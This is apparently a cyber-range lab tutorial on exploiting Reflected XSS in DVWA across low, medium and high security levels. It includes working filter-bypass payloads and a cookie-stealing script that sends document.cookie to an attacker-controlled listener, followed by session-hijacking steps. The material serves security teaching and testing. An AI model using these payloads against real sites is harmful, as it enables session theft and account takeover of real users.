## **INTRODUCTION**

Cross-Site Scripting (XSS) attacks happen when a web application is tricked into sending malicious code, usually as a browser-side script, to another user. This tutorial focuses on Reflected XSS, where the application includes unvalidated user input in its immediate response. This hands-on lab will show you how to find and exploit these vulnerabilities to steal HTTP session cookies and take over a user's session. You will use a Kali VM and the Damn Vulnerable Web Application (DVWA) to see how different inputs are handled by the application.

## **Lab access**

To support the completion of this scenario, you are provided with a Kali VM.

Browser-based access is provided via the web service for GUI.

  

|   |   |   |   |
|---|---|---|---|
|**VM**|**IP/URL**|**Username**|**Password**|
|Kali|192.168.125.100|kali|password|
|WebServer|http://192.168.125.150/|admin|password|

For VPN access steps see the Rules section.

## **OBJECTIVE**

The objective of this lab is to exploit a Reflected XSS vulnerability to steal the HTTP session cookies while bypassing the simple added restrictions.

## **SECTION 1: Low**

### **UNDERSTANDING YOUR WEB APPLICATION**

Before you can find vulnerabilities, you need to understand how the web application works. This means finding all the places a user can input information and seeing how the application responds.

1. Log in to the application via the login page - http://192.168.125.150/login.php (you can do this via the provided Kali VM or with your own VM)
    
2. Select the DVWA Security Level to **Low**.
    
3. Switch to the XSS (Reflected) page.
    

The web page has a field for a user's name. Let's start by entering "pentester".

![](https://cdn.cyberranges.com/public/user/62d5603224b42e000748a551/9e01a712_2022-07-26_16-08.png)

When you submit the name, the application displays it back on the page. Now we need to determine if this is done safely.

> |   |   |
> |---|---|
> ||**Reflection Point:** How does a basic web application take user input and display it back?|

Answer: _A web application typically uses an HTML form to capture input. When submitted, the data is sent to the server. If the server's code directly includes this data in the response sent back to the browser without cleaning it, the input is "reflected" on the page._

**NOTE:** If the application takes the user's input directly (e.g., "pentester") and reflects it on the page (e.g., "Hello pentester"), this is a good sign for an attacker. It means the front-end code is displaying exactly what was submitted. An attacker could potentially input a JavaScript payload like `<script>alert(‘1’)</script>` to make the browser display an alert, proving they can execute malicious code.

### **EXPLOITATION & MEETING OUR OBJECTIVE**

Click the "View Source" button to see what the application is doing behind the scenes.

```
 
1) <?php 
2) 
3) header ("X-XSS-Protection: 0"); 
4) 
5) // Is there any input? 
6) if( array_key_exists( "name", $_GET ) && $_GET[ 'name' ] != NULL ) { 
7)     // Feedback for end user 
8)     echo '<pre>Hello ' . $_GET[ 'name' ] . '</pre>'; 
9) } 
10) 
11) ?> 
```

The application's code does the following:

- **[Line 3]** Disables the browser's built-in XSS filter by setting the `X-XSS-Protection` header to `0`.
    
- **[Lines 6-8]** Checks for user input and, if present, echoes it back to the page without any validation or encoding.
    

> |   |   |   |
> |---|---|---|
> |||**Key:** The lack of validation or encoding in the server-side code is what creates the XSS vulnerability.|

### Contexts

The placement of your injected code matters. Here are a few examples of different contexts:

- Directly in a script tag: `<script> user input </script>`
    
- Inside an HTML comment: `<!-- user input -->`
    
- Attribute Name: `<div user input=test />`
    
- Tag Name: `<user input href="/test" />`
    
- Directly in CSS: `<style> user input </style>`
    
- HTML Context
    
- HTML Attribute Values
    

In our case, the input is reflected directly into the HTML body. You can confirm this by right-clicking the page, selecting "Inspect," and looking at the Inspector tab.

![](https://cdn.cyberranges.com/public/user/62d5603224b42e000748a551/b57b30ce_2022-07-26_16-18.png)

Now, let's inject some HTML. Submit this input: `<h1>pentester</h1>`

![](https://cdn.cyberranges.com/public/user/62d5603224b42e000748a551/2a8c277d_2022-07-26_16-24.png)

The browser renders our input as an `h1` tag because the application doesn't encode it. Now, let's try a basic XSS payload to confirm the vulnerability:

`<script>alert("XSS")</script>`

If you see a popup, you've successfully executed JavaScript in the user's browser.

> |   |   |
> |---|---|
> ||**Reflection Points:** How could an attacker use this vulnerability to steal sensitive information other than cookies?|

Answer: _An attacker could inject a script that captures keystrokes, scrapes the content of the page, or redirects the user to a phishing site._

Now, let's demonstrate a session takeover. Our goal is to steal the session cookie of a logged-in user.

1. **Set up a listener**: On your Kali VM, open a terminal and run the following commands to start a simple web server:
    
    ```
    mkdir www
    cd www
    sudo python -m http.server 80
    ```
    
2. **Craft the payload**: We'll use a script that sends the user's cookie to our server. The payload will look like this:
    
    `<script>document.location='http://192.168.125.100/?cookie='.concat(document.cookie)</script>`
    
3. **Deliver the payload**: In a real-world scenario, you would trick a user into clicking a malicious link. For this lab, simply open the following URL in the victim's browser:
    
    `http://192.168.125.150/vulnerabilities/xss_r/?name=<script>document.location='http://192.168.125.100/?cookie='.concat(document.cookie)</script>`
    

The victim's browser will be redirected to your server, and you'll see the captured cookie in your terminal.

![](https://cdn.cyberranges.com/public/user/62d5603224b42e000748a551/2e7ab71b_2022-07-26_18-36.png)

Finally, use the captured cookie to take over the user's session. Open an incognito window, go to the application's login page, and use the developer tools to replace the existing cookie with the one you captured. When you reload the page, you'll be logged in as the victim.

## **SECTION 2: Medium**

Now that you've successfully exploited a basic Reflected XSS vulnerability, let's increase the difficulty. Change the DVWA Security Level to "Medium" and we'll see how to bypass a simple filter.

### **EXPLOITATION**

Viewing the source code reveals a new line:

```

1) <?php 
2) 
3) header ("X-XSS-Protection: 0"); 
4) 
5) // Is there any input? 
6) if( array_key_exists( "name", $_GET ) && $_GET[ 'name' ] != NULL ) { 
7)     // Get input 
8)     $name = str_replace( '<script>', '', $_GET[ 'name' ] ); 
9) 
10)     // Feedback for end user 
11)     echo "<pre>Hello ${name}</pre>"; 
12) } 
13) 
14) ?> 
```

The application now tries to sanitize the input by removing the string `<script>`. However, this filter is easy to bypass.

> |   |   |
> |---|---|
> ||**Easy to Confuse:** `str_replace` vs. `preg_replace`|

`str_replace` is case-sensitive and only replaces the exact string it's looking for. `preg_replace`, on the other hand, uses regular expressions and can be configured to be case-insensitive, making it a more robust filtering option.

Here are a couple of ways to bypass this filter:

- **Change the case**: `<Script>alert("XSS")</script>`
    
- **Use nested tags**: `<scr<script>ipt>alert("XSS")</script>`
    

Try these payloads and you'll see that you can still execute your script. You can now repeat the same session takeover attack from the previous section.

## **SECTION 3: High**

Let's move on to the "High" security level. The application now uses a more advanced filter, but it's still possible to bypass it.

### **EXPLOITATION**

Here's the new source code:

```

1) <?php 
02)
2) header ("X-XSS-Protection: 0"); 
3) 
4) // Is there any input? 
5) if( array_key_exists( "name", $_GET ) && $_GET[ 'name' ] != NULL ) { 
6)     // Get input 
7)     $name = preg_replace( '/<(.*)s(.*)c(.*)r(.*)i(.*)p(.*)t/i', '', $_GET[ 'name' ] ); 
8) 
9)     // Feedback for end user 
10)     echo "<pre>Hello ${name}</pre>"; 
11) } 
12) 
13) ?> 
```

The application now uses `preg_replace` to remove any variation of the word "script", regardless of case. However, we can still execute JavaScript using event handlers.

> |   |   |
> |---|---|
> ||**Watch out for this:** Event handlers|

Event handlers, such as `onload`, `onclick`, and `onerror`, are attributes that can be added to HTML tags to execute JavaScript when a specific event occurs.

We can use an `img` tag with an invalid source to trigger an `onerror` event. Here's the payload:

`<img src=x onerror='alert("XSS")'>`

This payload will cause the browser to try and load an image from an invalid source, triggering the `onerror` event and executing our script. You can now use this technique to perform the same session takeover attack.

**NOTE:** It is not always possible to steal the victim's cookies. If the victim's cookies have the httpOnly flag set, you will not be able to access the victim's cookies using JavaScript. httpOnly is an additional flag included in a Set-Cookie HTTP response header.

## **CONCLUSION**

In this lab, you have learned how to identify and exploit Reflected XSS vulnerabilities. You have seen how even simple filters can be bypassed with a little creativity. Remember that viewing the page source is a great way to understand how the application is processing your input and to craft more effective payloads. You are now equipped with the foundational knowledge to start finding and exploiting these vulnerabilities in the real world.